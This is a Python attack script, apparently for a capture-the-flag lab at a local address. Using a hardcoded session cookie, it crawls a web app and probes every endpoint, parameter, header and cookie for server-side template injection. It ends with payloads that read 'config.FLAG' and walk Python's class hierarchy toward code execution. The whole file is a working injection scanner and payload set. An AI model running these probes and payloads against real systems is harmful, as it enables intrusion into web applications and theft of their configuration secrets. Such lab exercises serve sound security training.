import requests
import re
from html.parser import HTMLParser

TARGET = "http://127.0.0.1:32789"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
SSTI_PROBE = "{{7*7}}"

class LinkExtractor(HTMLParser):
    def __init__(self):
        super().__init__()
        self.links = set()
        self.form_actions = set()
    def handle_starttag(self, tag, attrs):
        d = dict(attrs)
        if tag == 'a' and 'href' in d:
            self.links.add(d['href'])
        if tag == 'form' and 'action' in d:
            self.form_actions.add(d['action'])

def get_links(url):
    try:
        r = requests.get(url, cookies=COOKIE, timeout=10)
        p = LinkExtractor()
        p.feed(r.text)
        all_links = set()
        for href in p.links | p.form_actions:
            if href.startswith('/'):
                all_links.add(href)
            elif href.startswith(TARGET):
                all_links.add(href.replace(TARGET, ''))
        return all_links, r.text, r.status_code
    except Exception as e:
        print(f"[!] Error {url}: {e}")
        return set(), "", None

# Step 1: Crawl
print("[*] Crawling endpoints...")
visited = set()
to_visit = ['/', '/login', '/home', '/profile']
while to_visit:
    path = to_visit.pop(0)
    if path in visited:
        continue
    visited.add(path)
    links, body, status = get_links(TARGET + path)
    new = links - visited
    to_visit.extend(new)
    print(f"  {path} (status={status}) -> {len(new)} new links")

all_eps = sorted(visited)
print(f"\n[*] Found {len(all_eps)} endpoints: {all_eps}")

# Step 2: Test each endpoint for SSTI rendering
print("\n[*] Testing SSTI rendering...")
PARAM_NAMES = ['name', 'username', 'query', 'search', 'input', 'data', 'value',
               'text', 'content', 'message', 'comment', 'title', 'subject',
               'body', 'description', 'email', 'firstname', 'lastname', 'q', 's', 'term']

for ep in all_eps:
    url = TARGET + ep
    # GET test
    for param in PARAM_NAMES[:8]:
        try:
            r = requests.get(url, params={param: SSTI_PROBE}, cookies=COOKIE, allow_redirects=False, timeout=5)
            if '49' in r.text and '{{' not in r.text:
                print(f"\n[!!!] SSTI RENDER (GET): {ep}?{param} -> status={r.status_code}")
                print(f"      Snippet: {r.text[:300]}")
        except:
            pass
    # POST test
    for param in PARAM_NAMES:
        try:
            data = {param: SSTI_PROBE}
            r = requests.post(url, data=data, cookies=COOKIE, allow_redirects=False, timeout=5)
            if '49' in r.text and '{{' not in r.text:
                print(f"\n[!!!] SSTI RENDER (POST direct): {ep} param={param} -> status={r.status_code}")
                print(f"      Snippet: {r.text[:300]}")
            if r.status_code == 302:
                loc = r.headers.get('Location', '')
                if loc:
                    if not loc.startswith('http'):
                        loc = TARGET + loc
                    r2 = requests.get(loc, cookies=COOKIE, timeout=5)
                    if '49' in r2.text and '{{' not in r2.text:
                        print(f"\n[!!!] SSTI RENDER (POST->redirect): {ep} param={param} -> {loc}")
                        print(f"      Snippet: {r2.text[:300]}")
        except:
            pass

# Step 3: Header/Cookie injection
print("\n[*] Testing Header/Cookie SSTI...")
for hdr, val in [('X-Forwarded-For', SSTI_PROBE), ('User-Agent', SSTI_PROBE),
                  ('Referer', SSTI_PROBE), ('Accept-Language', SSTI_PROBE)]:
    try:
        r = requests.get(TARGET + '/home', cookies=COOKIE, headers={hdr: val}, timeout=5)
        if '49' in r.text and '{{' not in r.text:
            print(f"[!!!] SSTI RENDER (Header {hdr}): snippet={r.text[:200]}")
    except:
        pass

# Cookie value
try:
    tc = dict(COOKIE)
    tc['custom'] = SSTI_PROBE
    r = requests.get(TARGET + '/home', cookies=tc, timeout=5)
    if '49' in r.text and '{{' not in r.text:
        print(f"[!!!] SSTI RENDER (Cookie custom)")
except:
    pass

# Step 4: Also check response body length differences for blind signal
print("\n[*] Checking response length differences on /profile with various payloads...")
base_data = {
    "lastname": "Doe", "email": "john@example.com",
    "loan_amount": "10000.0", "loan_term_months": "60", "monthly_payment": "212.47"
}
test_payloads = [
    ("normal", "John"),
    ("ssti_calc", "{{7*7}}"),
    ("ssti_if_true", "{% if 1==1 %}MATCH{% endif %}"),
    ("ssti_if_false", "{% if 1==2 %}MATCH{% endif %}"),
    ("ssti_config", "{{config.FLAG}}"),
    ("ssti_trigger", "{{''.__class__.__mro__[1].__subclasses__()}}"),
]
for label, payload in test_payloads:
    d = base_data.copy()
    d["name"] = payload
    try:
        r = requests.post(TARGET + "/profile", data=d, cookies=COOKIE, allow_redirects=False, timeout=5)
        print(f"  {label:<20} -> status={r.status_code}, len={len(r.text)}, location={r.headers.get('Location','')}")
    except Exception as e:
        print(f"  {label:<20} -> ERROR: {e}")

print("\n[*] Done.")
